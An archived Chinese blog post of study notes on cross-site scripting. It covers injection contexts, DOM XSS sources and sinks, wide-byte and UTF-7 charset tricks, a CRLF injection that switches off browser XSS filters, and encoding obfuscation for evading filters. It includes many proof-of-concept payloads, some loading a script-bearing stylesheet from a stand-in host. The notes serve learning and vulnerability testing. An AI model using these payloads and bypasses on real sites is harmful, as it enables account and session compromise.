---
title: '[旧文归档] XSS 笔记乱记'
author: su18
blog_name: 素十八
blog_url: https://su18.org/
source_url: https://su18.org/post/xss
published_at: '2019-04-28'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 你救赎的人 终将成为你的光
license: 版权归原作者所有
content_hash: sha256:721858a01d2ccf054ea6114efbe9064ac0b93c29c34d62ba0d2473847b7125a7
---

> **原文标题**：[旧文归档] XSS 笔记乱记
> **作者 / 博客**：su18（[素十八](https://su18.org/)）
> **原文链接**：<https://su18.org/post/xss>
> **发布日期**：2019-04-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 基础补充

HTML5提供了一个新的客户端存储机制:在浏览器端，使用SQLite数据库保存客服端数据，该机制允许使用JavaScript脚本操作SQL语句，从而与本地数据库进行交互。

同源策略规定:不同域的客户端脚本在没明确授权的情况下，不能读写对方的资源。

比如Ajax跨域访问，默认情况下是不允许跨域访问的，只有目标站点明确返回HTTP响应头:

Access-Control-Allow-Origin

HTTP请求头里的Referer只可读

DOM全程Document Object Model，文档对象模型，就是浏览器将HTML/XML这样的文档抽象成一个树形结构。这样方便JS进行读写操作。

URL编码方式有三类，escape、encodeURI、encodeURIComponent，对应的解码函数是:unescape、decodeURI、decodeURIComponent这三个编码函数是有差异的，甚至浏览器在自动URL编码中也存在差异。

HTTP响应中，charset=gbk

响应资源的类型与字符集。针对不同的资源类型会有不同的解析方式，这个会影响浏览器对响应体里的资源解析方式，因此可能带来安全问题。字符集也会影响浏览器的解码方式，同样可能带来安全问题。

HTML是由众多标签组成的，标签内还有对应的各种属性。这些标签可以不区分大小写，有的可以不需要闭合。属性的值可以用单引号，双引号，反单引号包围住，甚至不需要引号。多余的空格与tab毫不影响HTML的解析。

我们的很多数据都存在DOM树中，通过DOM树的操作可以非常容易地获取到我们的隐私数据。可能存储在以下位置:

HTML内容中；浏览器本地存储中，如Cookies；URL地址中。

当页面使用iframe方式嵌入一个页面时，父页与子页之间如何跨文档读写数据？

如果父页和子页是同域，他们可以使用contentWindow互相操作。

如果他们不同域，则必须遵守同源策略，但子页还是可以对父页的location值进行写操作，这样可以让父页重定向到其他网页，不过对location的操作仅仅只有写权限，而没有读权限，这样就不能获取到父页location url的内容否则有可能会造成隐私数据泄露，比如，有的网站将身份认证token存在于URL中。

AJAX的核心对象是XMLHttpRequest，一般简称为xhr。

AJAX是严格遵守同源策略的，新标准中来源域浏览器会自动带上Origin头，目标域要判断这个值，如果是自己预期的，则返回

Access-Control-Allow-Origin表示同意跨域，如果不这样做，浏览器会报权限错误。

这个就是CORS(Cross-Origin Resource Sharing)

子域cookie机制:设置cookie时，如果不指定domain的值，默认就是本域。可以指定domain为父级域，这样可以在不同的子域共享cookie。这个机制不允许设置cookie的domain为下一级子域或其他的外域。

路径cookie机制:设置cookie时，如果不指定path的值，默认就是目标页面的路径。

有什么办法跨路径读取cookie？可以通过跨iframe进行DOM操作。

所以，通过设置path不能防止cookie被盗。

HttpOnly机制:设置此标志后，客户端脚本无法读写cookie。

Secure Cookie机制:设置此标记的cookie仅在HTTPS层面安全传输。

本地cookie与内存cookie，

它与过期时间(expires字段)，如果没设置过期时间，就是内存cookie，会随着浏览器的关闭从内存中消失，如果设置了过期时间是未来的某个时间点，那么这样的cookie就会以文本形式保存在操作系统本地。

E4X技术可以混淆JS代码，甚至绕开一些过滤规则。

js函数劫持，一定程度上可以自动化分析 DOM XSS，可以动态解密一些混淆的代码。

XSS有三类，反射型，存储型，DOM XSS。

DOM XSS的代码并不需要服务器解析响应的直接参与，触发XSS靠的就是浏览器端的DOM解析，可以认为完全是客户端的事情。

**常见的输入点**

- document.URL
- document.URLUnencoded
- document.location(以及location的多个属性)
- document.referer
- window.location(以及location的多个属性)
- window.name
- xhr请求回来的数据
- document.cookie
- 表单项的值

**常见的输出点**

直接输出HTML内容，如：

- document.write(...)
- document.writeln(...)
- document.body.innerHtml=...

直接修改DOM树（包括DHTML事件），如：

- document.forms[0].action=...（以及其他集合，如一些对象的 src/href 属性等）
- document.attachEvent(...)
- document.create...(...)
- document.execCommand(...)
- document.body. ...(直接通过body对象访问 DOM)
- windows.attachEvent(...)

替换 document URL，如：

- document.location=...(以及直接赋值给 location 的href，host，hostname属性)
- document.location.hostname=...
- document.location.replace(...)
- document.location.assign(...)
- document.URL=...
- window.navigate(...)

打开或修改新窗口，如：

- document.open(...)
- window.open(...)
- window.location.href=...(以及直接赋值给location的 href，host，hostname 属性)

直接执行脚本，如：

- eval(...)
- window.execScript(...)
- window.setInterval(...)
- window.setTimeout(...)

CSRF跨站请求伪造，攻击过程有三个关键点，跨域发出了一个GET请求、可以无JS参与、请求是身份认证后的。

由客户端HTML标签等发出的跨域GET请求被认为是合法的，不在同源策略的限制中但是这些请求发出后并没能力得到目标页面响应的数据内容。

可以有JS参与，也可以没有。

对于POST请求，可以通过表单提交实现。

按照请求类型来区分，就是GET型与POST型CSRF。

按照攻击方式分类，就是HTML CSRF，JSON HiJacking攻击和Flash CSRF攻击等。

HTML中能够设置 src/href 等链接地址的标签都可以发起一个GET请求。

界面操作劫持是一种基于视觉欺骗的Web会话劫持攻击，通过在网页的可见输入控件上覆盖一个不可见的框(iframe)，使用户执行其中的恶意劫持代码。

主要分为三种，点击劫持，拖放劫持，触屏劫持。

# 漏洞挖掘

CSRF漏洞挖掘只要确认以下内容即可。

- 目标表单是否有有效的token随机串。
- 目标表单是否有验证码。
- 目标是否判断了Referer来源。
- 网站根目录下crossdomain.xml中的allow-access-from domain是否是通配符。
- 目标JSON数据似乎可以自定义callback函数等。

界面操作劫持的漏洞挖掘只要确认以下内容即可。

- 目标的HTTP响应头是否设置好了X-Frame-Options字段。
- 目标是否有JavaScript的Frame Busting机制。
- 用iframe嵌入目标网站试试，若成功，则说明漏洞存在。

## 普通XSS漏洞自动化挖掘思路

假设服务端不对用户输入与相应输出做任何编码与过滤

输出位置:

### 1.HTML标签之间

最普通的场景出现在 `<div id="body">[输出]</div>` ，可以直接提交：

```html
<script>alert(1)</script>
```

就可以触发XSS了，但是在下面这些标签中，则不会

```html
<title></title>
<textarea></textarea>
<xmp></xmp>
<iframe></iframe>
<noscript></noscript>
<noframes></noframes>
<plaintext></plaintext>
```

面对这个位置，我们需要先闭合标签

除了这些，还有两类特殊的标签 `<script>` 和 `<style>`，它们本身是不能嵌套标签的，而且payload构造情况会更灵活，除了闭合对应的标签外，还可以利用它们自身可执行脚本的性质来构造特殊的payload。

### 2.HTML标签之内

#### 1）输出在value属性内

最普通的场景出现在`<input type="text" value="[输出]" />` 位置，要触发XSS，有以下两种方法：

- 提交payload：`" onmouseover=alert(1) x="` ，这种是闭合属性，然后使用on事件来触发脚本。
- 提交payload：`"><script>alert(1)</script>` ，这种是闭合属性后又闭合标签，然后直接执行脚本。

如果在下面的场景：`<input type="hidden" value="[输出]" />` ，一般情况下，此时我们只能闭合 input 标签，否则由于hidden特性导致触发不了 XSS

如果在下面的场景：`<input value="[输出]" type="hidden"/>` ，和上面的仅仅是属性顺序不同，我们应该使用如下payload：

```html
1" onmouseover=alert(1) type="text
```

这样成功率更高，更有效率，而且将输出变为一个标准的输入框，鼠标移上去就可以触发XSS。

同样的，遇到disabled属性也是一样的方法。

#### 2）输出在 src/href/action 属性内

如 `<a href="[输出]">click me</a>` ，我们除了各种闭合之外，还可以：

```javascript
javascript:alert(1)//
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
```

前提是我们提交的payload必须出现在这些属性值的开头部分（data: 协议的必须作为整个属性值出现）

对于第一个 javascript: 伪协议，所有的浏览器都支持 ，不过有些差异。

对于第二个 data: 协议，仅IE浏览器不支持。

对于第一个，如果过滤了 / ，我们可以利用JavaScript逻辑与算数运算符，因为JavaScript是弱类型语言。

比如：`javascript:alert(1)-`

输出后点击同样触发，只不过浏览器会报错，这样的错误是可以屏蔽的：`window.onerror=function(){return true;}`

#### 3）输出在 on* 事件内

由于 on* 事件内是可以执行 JavaScript 脚本的。根据不同场景，我们需要弄清楚我们的输出是作为整个 on 事件的值出现，还是以某个函数的参数值出现，这个函数是什么等。不同场景可能需要不同的闭合策略，最终目标都是让我们的脚本能顺利执行。

#### 4）输出在 style 属性内

现在在 style 中执行脚本已经是 IE 浏览器独有的特性。对于 IE 来说，在标签的 style 属性中只要能注入 expression 关键词，并进行适当的闭合，我们就可以认为目标存在XSS，比如注入：

```css
1;xss:expression(if(!windows.x){alert(1);window.x=1;})
```

得到输出：

```html
<a href="#" style=“width:1;xss:expression(if(!windows.x){alert(1);window.x=1;})">click me</a>
```

#### 5）属性引用符号

HTML是一个很不严格的标记语言，属性值可以不用引号，或者使用单引号，双引号，反单引号（仅IE浏览器支持）进行引用。如：

```html
<a href=`javascript:alert(1)-html`>click me</a>
```

这样导致我们的闭合机制需要更灵活，以更大地提高检出率。因为如果同时提交'，"，` 三种引号进行闭合，可能会因为网站SQL注入防御屏蔽了单引号导致请求失败，而目标输出又是双引号进行属性值引用的。所以，对于XSS漏洞挖掘工具来说，需要具备识别闭合引号的有无及其类型，并提交针对性的闭合 payload。

### 3.成为 JavaScript 代码的值

我们的payload可以是

```html
</script><script>alert(1)</script>
";alert(1)//
```

与其他一样，这个地方就是闭合标签，或闭合变量值的引用。

### 4.请求中的玄机

在漏洞挖掘中，我们可以发送“探子请求”。在真正的payload攻击请求之前，总会发起一次无危害（不包含任何特殊符号的请求），主要有以下两个目的：

- 目标参数值是否会出现在响应上，如果不出现，就完全没必要进行后续的 payload 请求与分析
- 目标参数值出现在 HTML 的哪个部分。

这个“探子”，一般是26个字母+10个数字组合后，取8位左右的随机字符串，保证在响应的HTML中不会与已有的字符串冲突就行。知道探子的结构后，有利于我们进行定位，尤其是对于输入点有多组参数时，可以大大提高挖掘的效率。

### 5.关于存储型XSS挖掘

对于存储型的输出，一般位于：

- 表单提交后跳转到的页面有可能是输出点。
- 表单所在的页面有可能就是输出点。
- 表单提交后不见了，需要在整个网站去找目标输出点，这个需要爬虫对网站进行再次爬取分析，当然这个过程是可以优化的，比如使用页面缓存技术，判断目标页面是否变动，一般发送 Last-Modified 与 Etag 头部，根据响应状态码进行判断。

## DOM渲染

### HTML与JavaScript自解码机制

关于这个自解码机制，我们直接举一个例子：

```html
<input type="button" id="exec_btn" value="exec" onclick="document.write('<img src=@ onerror=alert(123) />')" />
```

我们假设 document.write 里的值是用户可控的输入，点击后，document.write 出现一段 img HTML，onerror里的 JavaScript 会执行。

如果我们现在有一段 HtmlEncode 函数如下：

```html
<script>
  function HtmlEncode(str){
    var s = "";
    if (str.length == 0) return "";
    s = str.replace(/&/g,"&amp;");
    s = s.replace(/</g,"&lt;");
    s = s.replace(/>/g,"&gt;");
    s = s.replace(/\"/g,"&quot;");
    return s;
  }
</script>
<input type="button" id="exec_btn" value="exec" onclick="document.write(HtmlEncode('<img src=@ onerror=alert(123) />'))" />
```

我们知道编码之后的结果是

```html
&lt;img src=@ onerror=alert(123) /&gt;
```

这样点击后会执行 alert(123) 吗，那下面这个呢？

```html
<input type="button" id="exec_btn" value="exec" onclick="document.write('&lt;img src=@ onerror=alert(123) /&gt;')" />
```

在两个例子中，document.write 的值似乎是一样的。实际结果是第一个例子点击不会执行alert(123)，而是在页面上完整的打印，而第二个例子会执行 alert(123)。

实际上，在点击第二个例子时，document.write 实际上是`<img src=@ onerror=alert(123) />`

原因如下：

onclick 里的这段 JavaScript 出现在 HTML 标签内，意味着这里的 JavaScript 可以进行 **HTML 形式的编码**，这种编码有以下两种：

- **进制编码：&#xH;（十六进制格式）、&#D;（十进制格式），最后的分号可以省略**
- **HTML实体编码；就是上面的HtmlEncode**

在 JavaScript 执行之前，HTML 形式的编码会自动解码。所以第二个例子与最初的例子是一样的结果。

那如果用户输入在`<script>` 标签里的 JavaScript 中，情况如下：

```html
<input type="button" id="exec_btn" value="exec" />
<script>
  function $(id){return document.getElementById(id);};
  $('exec_btn').onclick = function(){
    document.write('<img src=@ onerror=alert(123) />');
    //document.write('&lt;img src=@ onerror=alert(123) /&gt;');
  }
</script>
```

这样是可以执行 alert(123) 的，如果用户输入的是下面的内容：

```html
&lt;img src=@ onerror=alert(123) /&gt;
```

则不会，因为用户输入的这段内容上下文环境是 JavaScript，不是HTML，此时用户输入的这段内容要遵守的是 JavaScript 法则，即 JavaScript 编码，具体有如下几种形式：

- **Unicode形式：\uH（十六进制）**
- **普通十六进制：\xH**
- **纯转义：`\'、\"、\<、\>`这样在特殊字符之前加 \ 进行转义**

在 JavaScript 执行之前，这样的编码会自动解码。

### 具备 HtmlEncode 功能的标签

如下标签：

```html
<title></title>
<textarea></textarea>
<iframe></iframe>
<noscript></noscript>
<noframes></noframes>
```

`<xmp>` 没有 HtmlEncode 功能，`<plaintext>` 在 Firefox 与 Chrome 下有差异，Firefox下不会进行 HtmlEncode 编码，而 Chrome 下会，这样的差异有时候会导致安全问题。

### URL编码差异

浏览器在处理用户发起请求时的 urlencode 策略存在差异，导致在某些场景中出现 XSS 漏洞。

### DOM修正式渲染

我们经常通过网页源码功能来看所谓的”HTML源码“。这样看到的实际上是静态的。我们研究 DOM XSS 接触的必须是动态结果。

我们可以使用 F12 打开对应的调试工具，也可以执行以下 JavaScript 语句进行查看：

```html
document.documentElement.innerHTML;
```

通过这些，我们可以发现这些浏览器在 DOM 渲染上进行各种修正，不同的浏览器进行的这种修正可能存在一些差异。这种修正式的渲染可以用于绕过浏览器的 XSS Filter

“修正”功能不仅是浏览器的性质，其实在很多过滤器里都会有，有的人把这个过程叫做DOM重构。修正包括如下内容：标签正确闭合，属性正确闭合。

### 一种DOM fuzzing技巧

python代码：

```python
def get_template(template_file):
    """
    获取 fuzzing 的模板文件内容
    :param template_file:
    :return:
    """
    f = open(template_file)
    template = f.read()
    f.close()
    return template

def set_result(result_file, result):
    """
    生成 fuzzing 结果文件
    :param result_file:
    :param result:
    :return:
    """
    f = open(result_file, 'w')
    f.write(result)
    f.close()

if __name__ == '__main__':
    template = get_template("fuzz_xss_0.htm")
    fuzz_area_0 = template.find('<fuzz>')
    fuzz_area_1 = template.find('</fuzz>')
    fuzz_area = template[fuzz_area_0+6: fuzz_area_1].strip()
    # chars = [chr(47), chr(32), chr(10)]
    chars = []
    for i in range(255):  # ASCII码转换为字符
        if i != 62:
            chars.append(chr(i))

    fuzz_area_result = ''
    for c in chars:  # 遍历这些字符，逐一生成fuzzing内容
        fuzz_area_r = fuzz_area.replace('{{char}}', c)
        fuzz_area_r = fuzz_area_r.replace('{{id}}', str(ord(c)))
        fuzz_area_result += fuzz_area_r + '\n'
        print(fuzz_area_r)
    result = template.replace(fuzz_area, fuzz_area_result)
    set_result('r.htm', result)
```

模板：

```html
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="gbk">
    <title>Fuzz XSS 0</title>
</head>

<body>
<script>
    function $(x) {return document.getElementById(x);}
    function f(id) {
        $('result').innerHTML += id+'<br />';
    }
</script>

<h3>Fuzzing Result:</h3>
<script>
    {{id}}:<{{char}}script>f("{{id}}")</script>
</xmp>

<div id="result"></div><!-- fuzzing 成功的字符ASCII码存储在这 -->

<br />

<h3>Fuzzing...</h3>
<!-- 以下是待替换的模板标签内容 -->
<fuzz>
    {{id}}:<{{char}}script>f("{{id}}")</script><br />
</fuzz>>
</body>
</html>
```

就这两个简单的文件，fuzz_xss_0.py 会调用 fuzz_xss_0.htm 这个 fuzzing 模板去按需生成结果文件 r.htm，然后用浏览器打开r.htm，如果`<fuzz></fuzz>` 里的某项可以被浏览器正确执行，那么就会触发 f 函数， f 函数会往 id 为 result 的 `<div>` 标签里写模糊测试成功的字符串 ASCII码。

## DOM XSS挖掘

首先就要弄清楚输入点和输出点是什么

### 静态方法

静态方法如果想要工具化，可以使用下面这个链接提到的正则表达式来匹配：

输入点匹配的正则表达式如下

```shell
/(location\s*[\[.])|([.\[]\s*["']?\s*(arguments|dialogArguments|innerHTML|write(ln)?|open(Dialog)?|showModalDialog|cookie|URL|documentURI|baseURI|referrer|name|opener|parent|top|content|self|frames)\W)|(localStorage|sessionStorage|Database)/
```

输出点匹配的正则表达式如下

```shell
/((src|href|data|location|code|value|action)\s*["'\]]*\s*\+?\s*=)|((replace|assign|navigate|getResponseHeader|open(Dialog)?|showModalDialog|eval|evaluate|execCommand|execScript|setTimeout|setInterval)\s*["'\]]*\s*\()/
```

一旦发现页面存在可以特征，就进行人工分析，这是静态方法的代价。

### 动态方法

在模糊测试提交的内容都有如下一段代码：

document.write('d0m'+'x55')

如果这段代码顺利执行了，当前DOM树就会存在 d0mx55 文本节点，后续的检测工作只要判断是否存在这个文本节点即可。

```javascript
if(document.documentElement.innerHTML.indexOf('d0mx55')!=-1){
    alert('found dom xss');
};
```

以DOM树的改变为判断依据，简单且准确，不过同样无法避免那些逻辑判断上导致的漏报。

## 字符集缺陷导致的XSS

### 基本概念

#### 1.字符与字节

肉眼看到的一个文字或符号单元就是一个字符（包括乱码），一个字符可能对应 1~n 字节，1字节为 8 位，每一位都是 0 或 1 。

#### 2.字符集

一个字符对应 1~n 字节是由字符集与编码决定的。比如 ASCII 字符集就是一个字符对应 1 字节，不过 1 字节只用了 7 位，最高位用于其他目的，所以 ASCII 字符集共有 2 的 7 次方（128）个字符。

#### 3.字符集编码

每种字符集大都对应一种编码方式，常见的是 UTF-8 与 UTF-7

### 宽字节编码带来的安全问题

GB2312、GBK、GB18030、BIG5、Shift_JIS 等都是常说的宽字节，实际上只有两字节。

宽字节带来的安全问题主要是吃 ASCII 字符（一字节）的现象。

比如，在下面这个 PHP 示例，在 magic_quotes_gpc = On 的情况下，如何触发XSS？

```php
<?php header("Content-Type:text/html;charset=GBK"); ?>
<head>
<title> gb xss </title>
</head>
<script>
a = "<?php echo $_GET['x'];?>";
</script>
```

首先，我们想到，需要闭合双引号

```html
gb.php?x=1";alert(1)//
```

双引号会被转义成 `\"` ，导致闭合失败：

```html
a="1\";alert(1)//";
```

由于这个网页头部响应指明了这是GBK编码，GBK编码第一字节（高字节）的范围是 0x81~0xFE，第二字节（低字节）的范围是 0x40~0x7E 与 0x80~0xFE，这样的十六进制表示。

而\符号的十六进制表示为 0x5C，正好在 GBK 的低字节中，如果之前有一个高字节，那么正好会被组成一个合法字符，于是提交如下：

```html
gb.php?x=1%81";alert(1)//
```

双引号会继续被转义成 `\"` ，最终如下：

```
a="1[0x81]\";alert(1)//";
```

`[0x81]\` 组成了一个合法字符，于是之后的双引号就会产生闭合。就成功触发了XSS。

这些宽字节编码的高低位范围都不太相同。

有一点要注意，GB2312 是被GBK兼容的，它的高位范围是 0xA1~0xF7 ，低位范围是 0xA1~0xFE (0x5C 不在范围内)，把上面的 PHP 代码的 GBK 改为 GB2312，在浏览器中处理行为同 GBK。

### UTF-7 问题

UTF-7是 Unicode字符集的一种编码方式，不过并非是标准推荐的，现在仅IE浏览器还支持 UTF-7 的解析。

IE浏览器历史上出现以下好几类 UTF-7 XSS

#### 1.自动选择 UTF-7 编码

在IE 6/7 时代，如果没声明 HTTP 响应头字符集编码方式或声明错误：

```http
Content-Type: text/html;charset=utf-8 //声明字符集编码方式
Content-Type: text/html  // 未声明字符集编码方式
Content-Type: text/html；charset=uf-8 //声明错误的字符集编码方式
```

同时，`<meta http-equiv>` 未指定 charset 或指定错误，那么 IE 浏览器会判断响应内容中是否出现 UTF-7 编码的字符串，如果有当前页面会自动选择 UTF-7 编码方式，如下：

```html
<title> utf-7 xss </title>
+ADw-script+AD4-alert(document.location)+ADw-/script+AD4-
<div>123</div>
```

#### 2.通过 iframe 方式调用外部 UTF-7 编码的HTML 文件

父页通过 Content-Type 或 `<meta>` 标签来声明 UTF-7 编码，然后使用 `<iframe>` 标签嵌入外部 UTF-7 编码的HTML 文件，代码如下：

```html
<html>
<meta http-equiv="Content-Type" content="text/html; charset=utf-7">
<body>
<iframe src=" utf-71.html"/>
</body>
</html>
```

utf-71.html 的代码如下：

```html
<html>
+ADw-script+AD4-alert('XSS')+ADw-/script+AD4-
</html>
```

不过现在 IE 限制了 `<iframe>` 只能嵌入同域内的 UTF-7 编码文件，虽然曾经有通过重定向跳转到外域的方式绕过这个限制。

#### 3.通过 link 方式调用外部 UTF-7 编码的 CSS 文件

通过`<link>`标签嵌入外部 UTF-7 编码的 CSS文件，此时父页不需要声明 UTF-7 编码方式，代码如下：

```html
<html>
<title>123</title>
<link rel="stylesheet" href="http://www.evil.com/utf7.css" type="text/css" />
</html>
```

utf7.css可以在外域，代码如下：

```css
@charset "utf-7"
body+AHs-x:expression(if(!window.x)+AHs-alert(1)+ADs-window.x=1+ADsAfQ-)+AH0-
```

#### 4.通过指定 BOM 文件头

BOM 的全称为 Byte Order Mark，即标记字节顺序码，只出现在 Unicode 字符集中，BOM 出现在文件的最开始位置，软件通过识别文件的 BOM 来判断它的 Unicode 字符集编码方式，常见的BOM头如下表所示：

| 字符集编码 | BOM |
| --- | --- |
| UTF-8 | EF BB BF 可以不要 |
| UTF-16LE | FF FE |
| UTF-16BE | FE FF |
| UTF-32LE | FF FE 00 00 |
| UTF-32BE | 00 00 FE FF |
| UTF-7 | 2B 2F 76 和1字节以下：[38|39|2B|2F] 这 4 字节的组合翻译为对应的字符是：+/v8、+/v9、+/v+、+/v/ |

其中，LE 是 Little Endian，指低位字节在前，高位字节在后；BE是Big Endian，指高位字节在前，低位字节在后。

相关解析软件如果发现 BOM 是 +/v8 ，就认为目标文档是 UTF-7 编码。

在实际的攻击场景中，能控制目标网页开头部分的功能如下：

- 用户自定义的 CSS 样式文件
- JSON CallBack 类型的链接

## 绕过浏览器XSS Filter

IE 和 Chrome 两大浏览器拥有 XSS Filter机制，主要针对反射型 XSS，大体上采用的都是一种启发式的检测，根据用户提交的参数判断是否是潜在的XSS特征，并重新渲染响应内容保证潜在的 XSS 特征不会触发。

### 响应头 CRLF 注入绕过

如果目标网页存在响应头部 CRLF 注入，在 HTTP 响应头注入回车换行符，就可以注入头部：

```http
X-XSS-Protection:0
```

用于关闭 XSS Filter机制，这也是一种绕过方式。

例如：

```http
http://x.com/xx.action?id=%0d%0aContent-Type:%20text/html%0d%0aX-XSS-Protection:%200%0d%0a%0d%0ax%3Cscript&3Ealert(1);%3C/script%3Ey
```

### 针对同域的白名单

针对同域的白名单机制不是绕过，而是浏览器的性质。IE 和 Chrome 不太一样。

#### 1.IE的同域白名单

IE会判断Referer来源是否是本域，如果是，则 XSS Filter不生效。

如果直接请求`xss.php?x=<script>alert(1)</script>` 会被 IE XSS Filter 拦截下来，如果是通过同域内的 `<a>` 链接点击过来的，或者 `<iframe>` 直接嵌入，由于Referer 来源是同域，此时 XSS Filter 不生效，代码如下：

```html
<a href="xss.php?x=<script>alert(1)</script>" target="_blank">xxxx</a>
<iframe src=xss.php?x=%3Cscript%3Ealert(1)%3C/script%3E></iframe>
```

#### 2.Chrome的同域白名单

chrome的同域白名单机制和 IE 完全不一样，用法如下：

```html
xss.php?<scriptsrc=alert.js></script>
```

如果`<script>` 嵌入同域内的 js 文件，XSS Filter就不会防御，这个受 CSP 策略的影响。

### 场景依赖性高的绕过

#### 1.场景一

我们发现一个反射型XSS的参数值出现在JavaScript里，格式如下：

```html
<script>
var a='[userinput]';
...
</script>
```

提交`xxx.php?userinput=';alert(123)//` 得到如下语句：

```html
<script>
var a='';alert(123)//';
...
</script>
```

对于这样的场景，Chrome 的XSS Filter就无法有效地防御了，IE却可以

#### 2.场景二

如果PHP开启的GPC 魔法引号，那么下面这样的URL可以绕过 IE XSS Filter:

```html
xss.php?x=<script %00%00%00>alert(1)</script>
```

xss.php代码如下：

```php
<?php echo $_GET['x'] ?>
```

原因是：`%00` 会被 PHP 转义为 `\0` ,IE XSS Filter就因此被绕过，最终的输出结果是：

```html
<script \0\0\0>alert(1)</script>
```

除此之外，还有以下一些特性：

- IE 对 DOM XSS没有防御策略，但是 Chrome 就有。
- Chrome 还支持注入 data: 协议的 XSS，不过 data: 协议是空白域，不会对目标造成大的影响。

## 混淆的代码

### 浏览器的进制常识

浏览器中常用的进制混淆有八进制、十进制、十六进制。

十进制在 HTML 中可使用 `&#56;`来表示，用 & 和 # 作为前缀，中间为10进制数字，使用半角分号（;）作为后缀，其中后缀也可以没有。

十六进制使用 `&#x5a;` 来表示，比十进制多了个x，进制码中多了 a~f 这6个字符来表示 10~15，其中后缀也可以没有，而且x 和 a~f 这几个字符大小写不敏感。

在 CSS 的属性中，我们也只能用到十进制和十六进制， CSS兼容 HTML 中的进制表示形式，除此之外，十六进制还可以使用 \6c 的形式表示，即使用斜线作为进制数值前缀。

在 JavaScript 中可以直接通过 eval 执行的字符串有八进制和十六进制两种编码方式，其中八进制用`\56`表示，十六进制用`\x5c`表示。需要注意的是，这两种表示方式不能够直接给多字节字符编码（如汉字、韩文等），如果代码中应用了汉字并且需要进行进制编码，那么只能进行十六进制 Unicode 编码，其表示形式为`\u4ee3\u7801`

除此之外，我们也会遇到其他一些编码形式，如URIEncode，以及用进制数值表示 IP 的格式。

JavaScript 自身带有两个函数可以将代码转化为进制字符:

- char.toString(jinzhi) char为需要编码的单字，jinzhi为需要编码的进制
- String.fromCharCode(code,jinzhi) code为需要进制解码的数字，jinzhi为当前数字的进制

#### 1.HTML进制用法

举个例子，HTML代码如下：

```html
<img src=http://www.baidu.com/img/logo.png>
```

转换为十进制：

```html
<img src=&#104;&#116;&#116;&#112;&#058;&#047;&#047;&#119;&#119;&#119;&#046;&#098;&#097;&#105;&#100;&#117;&#046;&#099;&#111;&#109;&#047;&#105;&#109;&#103;&#047;&#108;&#111;&#103;&#111;&#046;&#112;&#110;&#103;>
```

转换为十六进制：

```html
<img src=&#x68;&#x74;&#x74;&#x70;&#x3a;&#x2f;&#x2f;&#x77;&#x77;&#x77;&#x2e;&#x62;&#x61;&#x69;&#x64;&#x75;&#x2e;&#x63;&#x6f;&#x6d;&#x2f;&#x69;&#x6d;&#x67;&#x2f;&#x6c;&#x6f;&#x67;&#x6f;&#x2e;&#x70;&#x6e;&#x67;>
```

当浏览器在运行这两行代码时，两张图片依然能够显示，就说明浏览器自身已经对上述编码做了自动解码。

HTML自编码中，十进制编码设定了其最小位数为3位，所以不够3位的数值用 0 补充，这在实际的代码混淆中很有用，它可以用来绕过一些站点的过滤器，不过不同的浏览器对所能支持的位数有一定的要求，如 IE 只能支持最大 7 位数值，而对 Chrome 来说，设置位数无限制。

另外，由于进制方式对字母的大小写不敏感，后缀";"也不是必需的，并且我们也可以将常规字符、十进制编码和十六进制编码字符混合，所以可以将代码混淆成如下形式：它依然是有效的：

```html
<img src=&#0104;&#0116;&#0116&#0112;&#X00003A;&#x00002F&#x00002f;baidu.com/&#x69;&#x6d;&#X67&#x2f;logo.png>
```

#### 2.CSS进制用法

例子如下：

```html
<div style="background:red;">1</div>
```

对其进行十进制编码和十六进制编码的效果分别如下：

```html
<div style="&#98;&#97;&#99;&#107;&#103;&#114;&#111;&#117;&#110;&#100;&#58;&#114;&#101;&#100;&#59;">1</div>
<div style="\62\61\63\6b\67\72\6f\75\6e\64:\0072\0065\0064;">1</div>
<div style="&#x62;&#x61;&#x63;&#x6b;&#x67;&#x72;&#x6f;&#x75;&#x6e;&#x64;&#x3a;&#x72;&#x65;&#x64;&#x3b;">1</div>
```

这里需要注意的是，如果使用 `\62\61` 形式进行十六进制编码，那么要注意将 CSS属性名和属性值之间的冒号留出来，否则代码将不会解析。同样，我们可以把以上三种编码方式混合到一个字符串中，代码依旧可以正确执行。

#### 3.JavaScript进制用法

假设原始语句如下：

```html
<script>eval("alert('你好')");</script>
```

其八进制和十六进制的代码如下：

```html
<script>eval("\141\154\145\162\164\050\047\u4f60\u597d\47\51");</script>
<script>eval("\x61\x6c\x65\x72\x74\x28\x27\u4f60\u597d\x27\x29");</script>
```

其中，中文部分一定要使用 Unicode 的形式，即 `\u` 加上汉字的十六进制编码。

另外，虽然十进制不能直接通过eval来执行，但可以使用 String.fromCharCode 函数先对数值进行解码，然后传递给eval执行

```html
<script>eval(String.fromCharCode(97,108,101,114,116,40,39,120,115,115,39,41,59));</script>
```

### 浏览器的编码常识

在 JavaScript 中，有三套编/解码的函数，分别为：

- escape/unescape
- encodeURI/decodeURI
- encodeURIComponent/decodeURIComponent

我们对字符串 `<Hello+World>` 用三种加密方式分别进行加密的结果如下所示：

| 加密方式 | 加密结果 |
| --- | --- |
| Escape | %3CHello+World%3E |
| encodeURI | %3CHello+World%3E |
| encodeURIComponent | %3CHello%2BWorld%3E |

三种加密的方法有少许区别：

**escape不编码的字符有69个：**

```html
* + - . / @ _ 0~9 a~z A~Z 而且escape对0~255以外的unicode值进行编码时输出%u****格式
```

**encodeURI不编码的字符有82个：**

```html
! # $ & ' ( ) * + , - . / : ; = ? @ _ ~ 0~9 a~z A~Z
```

**encodeURIComponent不编码的字符有71个：**

```html
! ' ( ) * - . _ ~ 0~9 a~z A~Z
```

另外，我们可以编写一个函数来使 escape可以对所有的字符进行编码，代码如下

```javascript
var ExEscape = function(str){
  var _a,_b;
  var _c="";
  for (var i = 0; i < str.length; i++) {
    _a = str.charCodeAt(i);
    _b = _a < 256 ? "%" : "%u"; //u不可以大写
    _b = _a < 16 ? "%0" : _b;
    _c += _b + _a.toString(16).toUpperCase(); //大小写皆可.toLowerCase()
  }
  return _c;
}
```

这样我们可以使用`eval(unescape(%61%6C%65%72%74%28%31%29));` 的形式来绕过过滤器对某些关键词的过滤。

### HTML 中的代码注入技巧

完整的 HTML 代码分为：标签名、属性名、属性值、文本、注释。

其中，属性可以是 JavaScript 事件、资源链接或 data 对象。

#### 1.标签

HTML标签不区分大小写

```html
<script></script>
<SCRIPT></ScRiPt>
```

